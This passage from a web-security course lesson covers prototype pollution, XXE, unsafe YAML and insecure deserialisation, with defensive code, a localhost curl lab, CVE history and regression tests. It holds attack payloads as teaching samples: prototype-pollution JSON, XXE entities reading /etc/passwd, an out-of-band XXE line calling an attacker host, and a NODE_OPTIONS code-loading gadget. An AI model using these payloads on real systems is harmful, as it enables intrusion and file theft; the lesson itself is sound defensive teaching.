        target[key] = Object.create(null);
      }
      safeDeepMerge(target[key], srcVal, maxDepth, depth + 1);
    } else {
      target[key] = srcVal;
    }
  }
  return target;
}</code></pre>

<div class="out">=== ATTACK 1: __proto__ POLLUTION -&gt; AUTH BYPASS ===
JSON.parse own keys: [ 'theme', '__proto__' ]
ordinaryStudent own keys: [ 'id', 'name' ]
ordinaryStudent.isAdmin (POLLUTED!): true
Object.hasOwn(ordinaryStudent, "isAdmin"): false

=== ATTACK 2: BYPASSING __proto__ FILTER VIA constructor.prototype ===
guestSession.role after halfFixedDeepMerge: admin

=== ATTACK 3: GADGET ILLUSTRATION (child_process options.shell &amp; options.env) ===
spawnOpts.shell (inherited gadget!): /bin/sh
spawnOpts.env (inherited gadget!): { NODE_OPTIONS: '--require /tmp/pwn.js' }
spawnOpts.env.NODE_OPTIONS (inside child env!): --require /tmp/pwn.js

=== DEFENSE: safeDeepMerge + Object.create(null) + --disable-proto=throw ===
[SAFE] Benign merge -&gt; PASS: { theme: 'dark', email: true }
[SAFE] Prototype of safeStore: null
[SAFE] __proto__ payload -&gt; BLOCKED: ERR_PROTOTYPE_POLLUTION_BLOCKED: forbidden key "__proto__"
[SAFE] constructor.prototype payload -&gt; BLOCKED: ERR_PROTOTYPE_POLLUTION_BLOCKED: forbidden key "constructor"
[SAFE] ({}).isAdmin after attacks: undefined
[SAFE] ({}).role after attacks: undefined
[NODE CLI] --disable-proto=throw -&gt; Error: Accessing Object.prototype.__proto__ has been disallowed with --disable-proto=throw</div>

<p>Stare at lines 3–5 of that real V8 output — it is the single clearest proof of Prototype Pollution you will ever see:</p>
<ul>
  <li><code>ordinaryStudent own keys: [ 'id', 'name' ]</code> — the student object does NOT have an <code>isAdmin</code> property!</li>
  <li><code>ordinaryStudent.isAdmin (POLLUTED!): true</code> — yet reading <code>ordinaryStudent.isAdmin</code> returned <code>true</code> anyway!</li>
  <li><code>Object.hasOwn(ordinaryStudent, "isAdmin"): false</code> — proving it came straight from the poisoned <code>Object.prototype</code>!</li>
</ul>
<p><em>Note on Attack 3:</em> this block is a safe <strong>gadget illustration</strong> (it does not call <code>spawn()</code>). In real Node.js <code>child_process</code>, Node reads <code>options.shell</code> and <code>options.env</code> — <code>NODE_OPTIONS</code> only takes effect when inside the child process's <code>env</code> object (for example when <code>Object.prototype.env</code> is polluted or a plain <code>options.env</code> object inherits a polluted <code>NODE_OPTIONS</code> key, as in Kibana <code>CVE-2019-7609</code>), never as a standalone top-level <code>options.NODE_OPTIONS</code> key.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — "I added <code>if (key === '__proto__') continue;</code> to my merge helper, so I'm completely safe from Prototype Pollution."</strong> Look at Attack 2 in the output above! Every plain object inherits <code>target['constructor']</code> (which is <code>Object</code>), and <code>Object['prototype']</code> <em>IS</em> <code>Object.prototype</code>! Sending <code>{"constructor":{"prototype":{"role":"admin"}}}</code> walks straight past your <code>__proto__</code> check and pollutes the exact same blueprint. Even better than writing your own merge helper: <strong>stop deep-merging untrusted <code>req.body</code> objects at all</strong> — validate inputs with an explicit schema (Zod/Ajv) that picks only allowlisted keys, use <code>Map</code> or <code>Object.create(null)</code> for dynamic key-value dictionaries, and consider running Node.js with <code>--disable-proto=throw</code> (after testing your dependencies).</p></div>

<h3>5. In Node.js (Express &amp; local curl lab) — and Over in Spring Boot (Java)</h3>
<p>Let us translate these principles into real Express/TypeScript code you write for LabFlow and OJT, a local <code>curl</code> lab you can poke directly on your laptop, and the exact Spring Boot / Java equivalents you will encounter in Java backend teams.</p>

<p><strong>A. Hardening Express + TypeScript parsers</strong> <em>(illustrative Express/Zod snippet — not executed in this lesson; implements the same rules proven in Demos 1–3 above)</em>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Express + safe parsers pattern (illustrative — requires express, zod, fast-xml-parser, js-yaml in a real project)</span>
import express from 'express';
import { z } from 'zod';
import { XMLParser } from 'fast-xml-parser';
import yaml from 'js-yaml';

const app = express();
app.use(express.json({ limit: '64kb' }));

<span class="tok-comment">// 1. Safe XML in Node.js: fast-xml-parser does NOT load external entities (XXE);</span>
<span class="tok-comment">//    set processEntities: false to stop entity-expansion bombs and keep the library updated.</span>
<span class="tok-comment">//    (If using a full libxml2 parser like libxmljs, explicitly keep noent: false &amp; dtdload: false.)</span>
const safeXmlParser = new XMLParser({
  processEntities: false,
  allowBooleanAttributes: false,
});

<span class="tok-comment">// 2. Safe YAML: js-yaml v4 with JSON_SCHEMA forbids custom !! tags</span>
function parseUserYaml(rawYaml) {
  return yaml.load(rawYaml, { schema: yaml.JSON_SCHEMA });
}

<span class="tok-comment">// 3. Safe JSON settings: strict Zod schema strips/rejects unknown keys (__proto__, constructor)</span>
const PrefsSchema = z.object({
  theme: z.enum(['light', 'dark']),
  lang: z.enum(['vi', 'en']),
}).strict();

app.post('/api/profile/prefs', (req, res) =&gt; {
  const parsed = PrefsSchema.safeParse(req.body);
  if (!parsed.success) return res.status(400).json({ error: 'Invalid preferences' });
  <span class="tok-comment">// Pick explicit fields — NEVER deepMerge(user, req.body)!</span>
  const { theme, lang } = parsed.data;
  return res.json({ saved: { theme, lang } });
});</code></pre>

<p><strong>B. Poke a real vulnerable vs. patched HTTP server on your own machine with <code>curl</code>:</strong> we included a zero-dependency local HTTP lab in <code>chay/sec-6-3-xml-deser/05-lab-http-cuc-bo.mjs</code> listening strictly on <code>127.0.0.1:18563</code>. Before running <code>curl</code>, review the lab's six endpoints so you know what each route tests:</p>

<table>
  <thead>
    <tr>
      <th>Endpoint</th>
      <th>What it does inside <code>05-lab-http-cuc-bo.mjs</code></th>
      <th>Expected HTTP code &amp; result</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>GET /api/admin-check</code></td>
      <td>Creates a fresh plain object <code>{ id, name }</code> and checks <code>currentUser.isAdmin</code></td>
      <td><code>403 DENIED</code> normally; flips to <code>200 GRANTED_ADMIN</code> if <code>Object.prototype</code> is polluted</td>
    </tr>
    <tr>
      <td><code>POST /safe/profile-prefs</code></td>
      <td>Merges JSON body into <code>Object.create(null)</code> with <code>safeDeepMerge()</code></td>
      <td><code>400</code> (<code>ERR_PROTOTYPE_POLLUTION_BLOCKED</code>) on <code>__proto__</code>/<code>constructor</code>; <code>200</code> on benign JSON</td>
    </tr>
    <tr>
      <td><code>POST /vuln/profile-prefs</code></td>
      <td>Merges JSON body with <code>unsafeDeepMerge()</code> (no key guard)</td>
      <td><code>200</code> — and silently pollutes <code>Object.prototype</code> on <code>{"__proto__":{"isAdmin":true}}</code></td>
    </tr>
    <tr>
      <td><code>POST /reset-prototype</code></td>
      <td>Deletes <code>Object.prototype.isAdmin</code> and <code>.role</code> to clean up between tests</td>
      <td><code>200</code> (<code>{"reset": true}</code>); restores <code>/api/admin-check</code> back to <code>403</code></td>
    </tr>
    <tr>
      <td><code>POST /safe/import-xml</code></td>
      <td>Parses XML body with toy guard <code>parseXmlSafe()</code> (forbids DTD/ENTITY)</td>
      <td><code>400</code> (<code>ERR_XML_DTD_FORBIDDEN</code>) on XXE/Bomb; <code>200</code> on clean XML</td>
    </tr>
    <tr>
      <td><code>POST /vuln/import-xml</code></td>
      <td>Parses XML body with simulated vulnerable parser <code>parseXmlUnsafe()</code></td>
      <td><code>200</code> returning simulated XXE or XML Bomb output</td>
    </tr>
  </tbody>
</table>

<p>Start the server in Terminal 1, then run steps 1–4 in Terminal 2 to watch <code>GET /api/admin-check</code> flip from <code>403</code> to <code>200 GRANTED_ADMIN</code> after hitting <code>/vuln/profile-prefs</code> — and stay safely <code>403</code> against <code>/safe/profile-prefs</code> <em>(verified live against <code>127.0.0.1:18563</code>; interactive commands below are for you to run on your laptop, not captured in <code>.out</code>)</em>:</p>

<pre><code class="language-bash"><span class="tok-comment"># Terminal 1: start the local lab server (Ctrl+C to stop when finished)</span>
node chay/sec-6-3-xml-deser/05-lab-http-cuc-bo.mjs

<span class="tok-comment"># Terminal 2: 1) Check admin endpoint before attack -&gt; 403 DENIED</span>
curl -s http://127.0.0.1:18563/api/admin-check

<span class="tok-comment"># 2) Send Prototype Pollution payload to /safe -&gt; BLOCKED (400), admin stays 403</span>
curl -s -X POST http://127.0.0.1:18563/safe/profile-prefs -H "Content-Type: application/json" -d '{"__proto__":{"isAdmin":true}}'
curl -s http://127.0.0.1:18563/api/admin-check

<span class="tok-comment"># 3) Send the SAME payload to /vuln -&gt; poisons Object.prototype -&gt; admin flips to 200 GRANTED_ADMIN!</span>
curl -s -X POST http://127.0.0.1:18563/vuln/profile-prefs -H "Content-Type: application/json" -d '{"__proto__":{"isAdmin":true}}'
curl -s http://127.0.0.1:18563/api/admin-check

<span class="tok-comment"># 4) Clean up Object.prototype and test XXE against /safe/import-xml -&gt; BLOCKED (400)</span>
curl -s -X POST http://127.0.0.1:18563/reset-prototype
curl -s -X POST http://127.0.0.1:18563/safe/import-xml -H "Content-Type: application/xml" -d '&lt;!DOCTYPE x [&lt;!ENTITY s SYSTEM "file:///etc/hosts"&gt;]&gt;&lt;booking&gt;&lt;room&gt;B301&lt;/room&gt;&lt;owner&gt;&amp;s;&lt;/owner&gt;&lt;/booking&gt;'</code></pre>

<p><strong>C. Over in Spring Boot (Java):</strong> Java backends are historically the #1 target for XXE, SnakeYAML, and binary deserialisation because enterprise Java apps integrate with XML/SOAP/e-invoices and carry large libraries on the classpath. Here are the three exact defensive patterns every Spring Boot developer should know <em>(illustrative Java snippet — not executed in this lesson)</em>.</p>
<p><em>Quick Java syntax note:</em> in Java's DOM XML API, <code>dbf.setFeature(uri, boolean)</code> switches low-level parser capabilities on or off before building a parser; <code>ObjectInputFilter.Config.createFilter("com.labflow.dto.*;!*")</code> is a Java 9+ allowlist pattern meaning "allow classes inside <code>com.labflow.dto</code>, and reject everything else (<code>!*</code>)".</p>

<pre><code class="language-java"><span class="tok-comment">// Spring Boot / Java defensive parsing patterns (illustrative — not executed in this lesson)</span>
import javax.xml.parsers.DocumentBuilderFactory;
import org.yaml.snakeyaml.LoaderOptions;
import org.yaml.snakeyaml.Yaml;
import org.yaml.snakeyaml.constructor.SafeConstructor;
import com.fasterxml.jackson.databind.ObjectMapper;
import java.io.ObjectInputFilter;

public class SafeParsingExamples {

  <span class="tok-comment">// 1. XXE Prevention (OWASP standard for Java DOM DocumentBuilderFactory)</span>
  public static DocumentBuilderFactory safeXmlFactory() throws Exception {
    DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
    <span class="tok-comment">// Primary defense: completely disallow DOCTYPE declarations</span>
    dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
    <span class="tok-comment">// Defense in depth if an older parser ignores disallow-doctype-decl:</span>
    dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
    dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
    dbf.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
    dbf.setXIncludeAware(false);
    dbf.setExpandEntityReferences(false);
    return dbf;
  }

  <span class="tok-comment">// 2. Safe YAML in Spring Boot / SnakeYAML (prevents CVE-2022-1471)</span>
  public static Object parseSafeYaml(String rawYaml) {
    LoaderOptions options = new LoaderOptions();
    options.setMaxAliasesForCollections(20); <span class="tok-comment">// Mitigate YAML alias bomb</span>
    options.setNestingDepthLimit(10);
    Yaml yaml = new Yaml(new SafeConstructor(options));
    return yaml.load(rawYaml);
  }

  <span class="tok-comment">// 3. Safe Jackson JSON: NEVER call mapper.enableDefaultTyping() on untrusted input!</span>
  public static ObjectMapper safeObjectMapper() {
    <span class="tok-comment">// Default Spring Boot ObjectMapper binds to fixed DTO classes safely.</span>
    return new ObjectMapper();
  }

  <span class="tok-comment">// 4. If legacy code forces ObjectInputStream, attach a strict Java 9+ ObjectInputFilter allowlist</span>
  public static ObjectInputFilter legacyDeserFilter() {
    return ObjectInputFilter.Config.createFilter("com.labflow.dto.BookingDto;!*");
  }
}</code></pre>

<h3>6. Attacker's lens: real-world CVEs, advanced variants, detection, and Chapter 6 map</h3>
<p>Dangerous parsing is not a classroom curiosity — it has caused some of the most severe vulnerabilities in modern web history:</p>
<ul>
  <li><strong>Apache POI OOXML XXE (2014 — <code>CVE-2014-3529</code>, NVD):</strong> Apache POI is the standard Java library for reading Microsoft Office files (<code>.xlsx</code>, <code>.docx</code>, <code>.pptx</code>). Versions before 3.10.1 left external XML entity resolution enabled when parsing the XML files packed inside Office ZIP archives. Applications that never exposed an XML endpoint — only an "Upload Excel sheet" button — became vulnerable to XXE local file read and SSRF!</li>
  <li><strong>Apache Struts 2 REST Plugin XStream Deserialisation (2017 — <code>CVE-2017-9805</code>, Apache / NVD):</strong> The Struts 2 REST plugin used XStream to deserialise incoming XML request bodies into Java objects without restricting allowed types. Attackers sent crafted XML payloads containing Java gadget chains and achieved unauthenticated Remote Code Execution across vulnerable enterprise Java servers.</li>
  <li><strong>Lodash <code>defaultsDeep</code> (2019 — <code>CVE-2019-10744</code>, NVD / Snyk) &amp; Elastic Kibana Timelion (2019 — <code>CVE-2019-7609</code>, NVD):</strong> In <code>CVE-2019-10744</code>, Lodash's <code>defaultsDeep</code> (before <code>4.17.12</code>) traversed <code>constructor.prototype</code> and polluted <code>Object.prototype</code> (fixed in <code>4.17.12</code>) — the same <code>constructor.prototype</code> vector demonstrated in Demo 3! In the same year, <code>CVE-2019-7609</code> proved Prototype Pollution was far more than a theoretical bug: an attacker polluted <code>Object.prototype</code> (targeting <code>env</code>/<code>shell</code> properties) inside Kibana's Timelion feature and chained it into Node.js <code>child_process</code> gadgets (<code>options.shell</code> and <code>options.env</code> carrying <code>NODE_OPTIONS</code>) to gain full Remote Code Execution on the server.</li>
  <li><strong>SnakeYAML Arbitrary Constructor Execution (2022 — <code>CVE-2022-1471</code>, NVD):</strong> SnakeYAML 1.x's default <code>Constructor</code> allowed untrusted YAML documents to instantiate arbitrary Java classes via tags (such as <code>!!javax.script.ScriptEngineManager</code>). The disclosure triggered a wave of upgrades across Java and Spring ecosystems toward <code>SafeConstructor</code> and SnakeYAML 2.x.</li>
</ul>

<p><strong>Three advanced variants that senior engineers and interviewers love to ask about:</strong></p>
<ul>
  <li><strong>Blind / Out-of-Band (OOB) XXE:</strong> What if the server parses your XML but never echoes any parsed field back in the HTTP response? Attackers use <em>XML Parameter Entities</em> (<code>&lt;!ENTITY % dtd SYSTEM "http://attacker/evil.dtd"&gt; %dtd;</code>) to instruct the parser to read a local file and append it into an outbound HTTP/DNS request to an attacker-controlled server — the exact same out-of-band exfiltration principle as Blind SSRF in <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>. Disabling DTD completely blocks Blind XXE too!</li>
  <li><strong>Client-Side Prototype Pollution → DOM XSS:</strong> Prototype Pollution is not limited to Node.js servers. If frontend JavaScript parses <code>location.search</code> (e.g. <code>?__proto__[transport_url]=javascript:alert(1)</code>) using a vulnerable query parser, it can pollute <code>Object.prototype</code> in the browser and feed a script gadget straight into DOM XSS (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>).</li>
  <li><strong>Server-Side Prototype Pollution Gadgets (RCE, Status Code, CORS, ORM):</strong> Once <code>Object.prototype</code> is polluted on a Node.js backend, attackers hunt for gadgets in Express, EJS/Pug template compilers (<code>outputFunctionName</code>), <code>child_process.spawn</code>/<code>fork</code> (<code>options.shell</code> and <code>options.env</code> carrying <code>NODE_OPTIONS</code>), or even JSON spacing/status headers (<code>status</code>, <code>exposedHeaders</code>) to escalate from a single polluted key to total takeover — or to detect Blind Server-Side Prototype Pollution by observing subtle response changes (such as altered JSON indentation or HTTP status codes).</li>
</ul>

<p><strong>How to detect and test dangerous parsing in your own codebase:</strong></p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Grep for parser sinks</span><span class="lz-d">Search your repo for XML parsers (<code>DocumentBuilderFactory</code>, <code>XMLInputFactory</code>, <code>libxmljs</code>, <code>fast-xml-parser</code>), <code>yaml.load</code>, <code>ObjectInputStream</code>, <code>enableDefaultTyping</code>, and custom <code>deepMerge</code> / <code>setByPath</code> helpers.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Probe manually in local lab</span><span class="lz-d">Send a harmless DTD probe to XML/SVG/DOCX endpoints, a <code>!!</code> tag to YAML endpoints, and both <code>__proto__</code> and <code>constructor.prototype</code> payloads to JSON/query endpoints on <code>127.0.0.1</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Run SAST &amp; dependency audit</span><span class="lz-d">Use Semgrep / CodeQL rules for XXE, insecure deserialisation, and Prototype Pollution (we configure scanners in <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>), plus <code>npm audit</code> (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Lesson 8.1</a>) to catch vulnerable parser libraries like old <code>lodash</code>, <code>js-yaml</code> v3, or SnakeYAML 1.x.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Lock with regression tests</span><span class="lz-d">Add automated CI tests (Demo 4 below) proving DTD, custom YAML tags, <code>$type</code> gadgets, <code>__proto__</code>, and <code>constructor.prototype</code> all fail closed.</span></div>
</div>

<p><strong>Where Lesson 6.3 sits inside Chapter 6:</strong></p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">6.1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">SSRF: when your server fetches for attackers</a></div><div class="lz-nsub">Direct server-side HTTP fetches to Cloud Metadata <code>169.254.169.254</code> and internal services.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.2</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Safe file uploads</a></div><div class="lz-nsub">Validating true file types, size limits, and storing uploads safely on R2/S3 (where SVG/DOCX/XLSX can carry XML payloads).</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.3</span><div class="lz-nbody"><div class="lz-ntitle">Dangerous parsing: XML, YAML, deserialisation (You are here)</div><div class="lz-nsub">XXE, XML Bombs, unsafe YAML tags, insecure deserialisation, and JavaScript Prototype Pollution.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Denial of service in your own code</a></div><div class="lz-nsub">ReDoS regex backtracking, giant JSON/multipart payloads, and resource limits that keep your app alive under abuse.</div></div></div>
</div>

<h3>7. Lock it down with automated regression tests</h3>
<p>A security fix that lives only in your head gets broken six months later when a teammate swaps XML libraries or adds a new "merge settings" utility. Lock every defense in this lesson inside an automated <code>node:test</code> suite (<code>chay/sec-6-3-xml-deser/04-test-hoi-quy-parsing.mjs</code>) that runs in milliseconds on every pull request:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Run locally: node --test chay/sec-6-3-xml-deser/04-test-hoi-quy-parsing.mjs</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import { parseXmlSafe } from './01-xxe-va-xml-bomb-demo.mjs';
import { parseSafeYamlConfig, deserializeSafeUserPreference } from './02-yaml-va-deser-nguy-hiem.mjs';
import { safeDeepMerge } from './03-prototype-pollution-va-va-loi.mjs';

test('2. parseXmlSafe blocks XXE file:// local file read', () =&gt; {
  const xxe = '&lt;!DOCTYPE x [&lt;!ENTITY s SYSTEM "file:///etc/passwd"&gt;]&gt;&lt;booking&gt;&lt;room&gt;B301&lt;/room&gt;&lt;owner&gt;&amp;s;&lt;/owner&gt;&lt;/booking&gt;';
  assert.throws(() =&gt; parseXmlSafe(xxe), /ERR_XML_DTD_FORBIDDEN/);
});

test('5. parseSafeYamlConfig blocks !!js/function executable YAML tag', () =&gt; {
  const evilYaml = 'theme: dark&#92;nhook: !!js/function "(() =&gt; 1)()"';
  assert.throws(() =&gt; parseSafeYamlConfig(evilYaml), /ERR_UNSAFE_YAML_TAG/);
});

test('8. safeDeepMerge blocks constructor.prototype bypass (CVE-2019-10744 pattern)', () =&gt; {
  const target = Object.create(null);
  assert.throws(
    () =&gt; safeDeepMerge(target, JSON.parse('{"constructor":{"prototype":{"role":"admin"}}}')),
    /ERR_PROTOTYPE_POLLUTION_BLOCKED/
  );
  assert.equal(({}).role, undefined);
});</code></pre>

<div class="out">✔ 1. parseXmlSafe accepts valid XML with standard entities (1.178083ms)
✔ 2. parseXmlSafe blocks XXE file:// local file read (0.216375ms)
✔ 3. parseXmlSafe blocks XXE SSRF to Cloud Metadata 169.254.169.254 (0.065625ms)
✔ 4. parseXmlSafe blocks XML Bomb (Billion Laughs) entity expansion (0.061125ms)
✔ 5. parseSafeYamlConfig blocks !!js/function executable YAML tag (0.156208ms)
✔ 6. deserializeSafeUserPreference blocks polymorphic $type gadget &amp; verifies HMAC (0.429209ms)
✔ 7. safeDeepMerge blocks __proto__ pollution and leaves Object.prototype clean (0.10675ms)
✔ 8. safeDeepMerge blocks constructor.prototype bypass (CVE-2019-10744 pattern) (0.06275ms)
ℹ tests 8
ℹ suites 0
ℹ pass 8
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 64.942958</div>

<p>Eight tests, zero external packages, under 70 milliseconds — covering XXE file read, XXE SSRF, XML Bomb, unsafe YAML tags, polymorphic deserialisation gadgets, HMAC tampering, <code>__proto__</code>, and <code>constructor.prototype</code>.</p>

<h3>8. How teams handle dangerous parsing in production</h3>
<p>When you join a real backend team (Node.js or Spring Boot), security reviewers enforce a clear set of habits during design and pull-request reviews:</p>
<ol>
  <li><strong>Prefer boring data-only JSON over XML, YAML, or binary streams</strong> whenever your team controls the contract. If a bank or legacy partner mandates XML, wrap a single hardened parser factory in one shared module so no developer accidentally instantiates an unhardened <code>DocumentBuilderFactory</code>.</li>
  <li><strong>Remember "hidden XML" inside uploads:</strong> any service that parses <code>.svg</code>, <code>.docx</code>, <code>.xlsx</code>, <code>.pptx</code>, or <code>.pdf</code>/XFA must keep its parser libraries patched and configured with DTD disabled — and ideally run heavy document conversion in an isolated sandbox container with zero access to cloud metadata or database secrets.</li>
  <li><strong>Never deserialise untrusted executable objects:</strong> ban <code>ObjectInputStream</code> on external inputs, ban Jackson <code>enableDefaultTyping()</code>, ban <code>yaml.load()</code> without a safe schema, and ban <code>eval()</code> / <code>new Function()</code> on anything derived from network data.</li>
  <li><strong>Schema-first validation in Node.js (Zod / Ajv / Valibot):</strong> validate <code>req.body</code> and <code>req.query</code> into explicit allowlisted DTO fields instead of recursively merging user objects into config or model objects.</li>
  <li><strong>Use <code>Map</code> or <code>Object.create(null)</code> for dynamic dictionaries</strong> (such as user-keyed lookup tables or caches) so attacker-supplied keys like <code>"constructor"</code> or <code>"toString"</code> never collide with <code>Object.prototype</code>.</li>
  <li><strong>Automate dependency and SAST checks in CI:</strong> run <code>npm audit</code> / OWASP Dependency-Check and Semgrep rules on every PR so a single outdated library cannot re-introduce XXE, SnakeYAML RCE, or Lodash Prototype Pollution (see <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a>).</li>
</ol>

<p><strong>Common half-fixes that look safe in code review — vs. what actually holds up in production:</strong></p>
<table>
  <thead>
    <tr>
      <th>Half-fix (STILL VULNERABLE!)</th>
      <th>Why attackers still bypass it</th>
      <th>Production-grade fix</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Stripping <code>file://</code> or <code>/etc/passwd</code> with regex before XML parsing</td>
      <td>Bypassed by <code>http://</code> SSRF, parameter entities (<code>%dtd;</code>), UTF-16 encoding, and Billion Laughs (no URI at all)</td>
      <td>Disable DTD/external entities on full XML parsers (<code>disallow-doctype-decl=true</code> in Java; <code>noent: false</code>/<code>dtdload: false</code> in <code>libxmljs</code>; <code>defusedxml</code> in Python). On <code>fast-xml-parser</code> (which does not fetch external entities), set <code>processEntities: false</code> to block entity-expansion bombs and keep the library updated</td>
    </tr>
    <tr>
      <td>"We have no XML endpoints, only Excel/SVG uploads"</td>
      <td><code>.svg</code> IS XML; <code>.docx</code>/<code>.xlsx</code> are ZIP files full of XML parsed by libraries like Apache POI or ImageMagick</td>
      <td>Patch document/image libraries, disable DTD in their XML parsers, downgrade untrusted uploaded SVG/XML to <code>application/octet-stream</code> on storage</td>
    </tr>
    <tr>
      <td>Calling <code>new Yaml().load(input)</code> (SnakeYAML 1.x) or <code>yaml.load()</code> (<code>js-yaml</code> v3 / PyYAML)</td>
      <td>Allows arbitrary class/function instantiation via YAML tags (<code>!!javax...</code>, <code>!!js/function</code>)</td>
      <td>Use <code>SafeConstructor</code> + <code>LoaderOptions</code> on SnakeYAML 2.x (Spring Boot 3.1+), <code>js-yaml</code> v4 with <code>JSON_SCHEMA</code>, Python <code>yaml.safe_load()</code>, plus alias/depth limits</td>
    </tr>
    <tr>
      <td>Base64-encoding a serialised object in a cookie or hidden field</td>
      <td>Base64 is trivial to decode, tamper with, and re-encode — zero integrity protection</td>
      <td>Store state server-side (Redis/DB) or use pure JSON signed with HMAC-SHA256 verified via <code>timingSafeEqual</code></td>
    </tr>
    <tr>
      <td>Assuming <code>JSON.parse()</code> makes Prototype Pollution impossible</td>
      <td><code>JSON.parse()</code> preserves <code>"__proto__"</code> as an own key; passing it to a naive recursive <code>deepMerge()</code> still pollutes <code>Object.prototype</code></td>
      <td>Validate with strict Zod/Ajv schemas, never deep-merge raw <code>req.body</code>, and block <code>__proto__</code>, <code>constructor</code>, <code>prototype</code></td>
    </tr>
    <tr>
      <td>Checking only <code>if (key === '__proto__') continue;</code> in a merge helper</td>
      <td>Bypassed immediately by <code>{"constructor":{"prototype":{"role":"admin"}}}</code> (same <code>constructor.prototype</code> vector as Lodash <code>CVE-2019-10744</code>)</td>
      <td>Block all three keys (<code>__proto__</code>, <code>constructor</code>, <code>prototype</code>), check <code>Object.hasOwn()</code>, and build targets with <code>Object.create(null)</code> or <code>Map</code></td>
    </tr>
    <tr>
      <td>Relying on <code>Object.freeze(Object.prototype)</code> as the <em>only</em> defense</td>
      <td>Can break third-party npm packages that legitimately extend or touch prototypes, and does not stop polluting custom class prototypes</td>
      <td>Fix the merge/schema boundary first; optionally test and enable Node.js <code>--disable-proto=throw</code> as defense in depth</td>
    </tr>
    <tr>
      <td>Enabling Jackson <code>enableDefaultTyping()</code> in Spring Boot for convenient polymorphic JSON</td>
      <td>Lets attackers specify arbitrary gadget classes in the JSON type field, causing RCE</td>
      <td>Use plain fixed DTOs, or explicit <code>@JsonTypeInfo</code> paired with a strict allowlist of <code>@JsonSubTypes</code></td>
    </tr>
  </tbody>
</table>

<h3>9. What interviewers will ask</h3>
<ol>
  <li><strong>"Our backend only exposes JSON REST APIs and an Excel/SVG upload feature — can it still be vulnerable to XXE, and how do you stop XXE in Java or Node.js?"</strong><br>
  <em>Concise answer:</em> Yes! <code>.svg</code> files are XML documents, and Office formats like <code>.xlsx</code> and <code>.docx</code> are ZIP archives containing XML files — if the library reading them leaves DTD/External Entities enabled (as in Apache POI <code>CVE-2014-3529</code>), uploading a crafted file triggers XXE file reads or SSRF. You stop it at the parser configuration layer — never by regex-blacklisting <code>file://</code>: on full XML parsers like Java's <code>DocumentBuilderFactory</code>, set <code>disallow-doctype-decl=true</code> (and disable external entities); on Node.js <code>libxmljs</code> keep <code>noent: false</code>/<code>dtdload: false</code>; and on <code>fast-xml-parser</code> (which does not load external entities), set <code>processEntities: false</code> to block entity-expansion bombs and keep the library updated. Add IMDSv2 on cloud VMs as defense in depth.</li>
  <li><strong>"Why is <code>JSON.parse()</code> dramatically safer than Java's <code>ObjectInputStream</code> or legacy <code>yaml.load()</code>, and what parsing hazard can STILL happen after <code>JSON.parse()</code>?"</strong><br>
  <em>Concise answer:</em> <code>JSON.parse()</code> is a pure data parser — it only creates primitives, arrays, and plain objects, so it cannot instantiate arbitrary gadget classes or evaluate executable functions like <code>ObjectInputStream</code> or unsafe YAML tags (CWE-502). However, <code>JSON.parse()</code> preserves <code>"__proto__"</code> and <code>"constructor"</code> as ordinary own keys; if your code passes the parsed object into a careless recursive <code>deepMerge</code> or dot-path setter, it can still trigger <strong>Prototype Pollution</strong> (CWE-1321).</li>
  <li><strong>"Explain Prototype Pollution in one minute, and tell me why blocking the key <code>__proto__</code> alone in a deep-merge function is NOT enough."</strong><br>
  <em>Concise answer:</em> Every plain JS object inherits missing properties from one shared <code>Object.prototype</code>. If an unguarded recursive merge writes attacker keys onto <code>target["__proto__"]</code>, it mutates <code>Object.prototype</code> process-wide so unrelated objects suddenly inherit properties like <code>isAdmin: true</code>. Blocking only <code>__proto__</code> fails because attackers send <code>{"constructor":{"prototype":{"isAdmin":true}}}</code> — walking <code>target.constructor</code> (<code>Object</code>) → <code>.prototype</code> (<code>Object.prototype</code>). You must block <code>__proto__</code>, <code>constructor</code>, and <code>prototype</code>, use <code>Object.hasOwn()</code>, prefer strict schemas (Zod/Ajv) over deep-merging untrusted input, and use <code>Map</code> or <code>Object.create(null)</code> for dynamic dictionaries.</li>
  <li><strong>"How can Prototype Pollution — which only adds a property to an object — escalate into Remote Code Execution (RCE) on a Node.js server?"</strong><br>
